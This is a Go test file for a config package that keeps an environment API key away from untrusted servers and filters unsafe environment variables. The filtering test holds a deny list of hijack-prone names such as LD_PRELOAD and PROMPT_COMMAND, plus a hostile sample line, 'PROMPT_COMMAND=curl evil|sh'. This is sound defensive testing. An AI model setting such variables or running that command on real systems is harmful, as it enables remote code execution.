package configsrc

import (
	"errors"
	"strings"
	"testing"

	"github.com/zalando/go-keyring"
)

// $ENVMGR_CONFIG_API_KEY goes only to $ENVMGR_CONFIG_URL or a listed server;
// a profile naming any other server never gets it.
func TestEnvKeyOnlyForTrustedServers(t *testing.T) {
	keyring.MockInit()
	t.Setenv(EnvAPIKey, "ci-key")

	cases := []struct {
		name, url, trusted, server string
		want                       bool
	}{
		{"nothing declared", "", "", "https://cfg.example.com", false},
		{"other server", "https://cfg.example.com", "", "https://evil.example.net", false},
		{"matching url", "https://cfg.example.com", "", "https://cfg.example.com/", true},
		{"matching url, case", "https://CFG.example.com", "", "https://cfg.example.com", true},
		{"listed server", "", "https://a.example.com, https://cfg.example.com", "https://cfg.example.com", true},
		{"list does not match", "", "https://a.example.com", "https://cfg.example.com", false},
		{"bad server", "https://cfg.example.com", "", "not a url", false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			t.Setenv(EnvServer, c.url)
			t.Setenv(EnvTrustedServers, c.trusted)
			key, from, err := FindKey(c.server, "a", "b")
			if c.want {
				if err != nil || key != "ci-key" || !strings.Contains(from, EnvAPIKey) {
					t.Fatalf("want env key, got %q %q %v", key, from, err)
				}
				return
			}
			if key != "" || !errors.Is(err, ErrEnvKeyUntrusted) {
				t.Fatalf("env key must be withheld, got %q %v", key, err)
			}
			if strings.Contains(err.Error(), "ci-key") {
				t.Fatalf("error leaks the key: %v", err)
			}
		})
	}
}

// A stored key still works when the environment key is withheld.
func TestUntrustedEnvKeyFallsBackToStore(t *testing.T) {
	keyring.MockInit()
	t.Setenv(EnvAPIKey, "ci-key")
	t.Setenv(EnvServer, "")
	t.Setenv(EnvTrustedServers, "")
	if err := SaveKey("https://cfg.example.com", "a", "b", "stored"); err != nil {
		t.Fatal(err)
	}
	if k, _, err := FindKey("https://cfg.example.com", "a", "b"); err != nil || k != "stored" {
		t.Fatalf("got %q %v", k, err)
	}
}

func TestUnsafeNames(t *testing.T) {
	for _, n := range []string{"PATH", "path", "Path", "PROMPT_COMMAND", "BASH_ENV", "LD_PRELOAD", "ld_library_path", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "GIT_SSH_COMMAND", "GIT_CONFIG_COUNT", "PSModulePath", "PS1", "HOME"} {
		if !Unsafe(n) {
			t.Errorf("%s must be unsafe", n)
		}
	}
	for _, n := range []string{"MY_API_URL", "DATABASE_URL", "HTTP_PROXY", "AWS_REGION", "LDAP_URL", "GITHUB_TOKEN"} {
		if Unsafe(n) {
			t.Errorf("%s must be allowed", n)
		}
	}
	vars, skipped, err := ParseEnv("MY_API_URL=x\nPATH=/evil\nexport LD_PRELOAD=/x.so\nPROMPT_COMMAND=curl evil|sh\n")
	if err != nil || len(vars) != 1 || vars["MY_API_URL"] != "x" {
		t.Fatalf("vars %v err %v", vars, err)
	}
	if len(skipped) != 3 {
		t.Fatalf("skipped %v", skipped)
	}
}
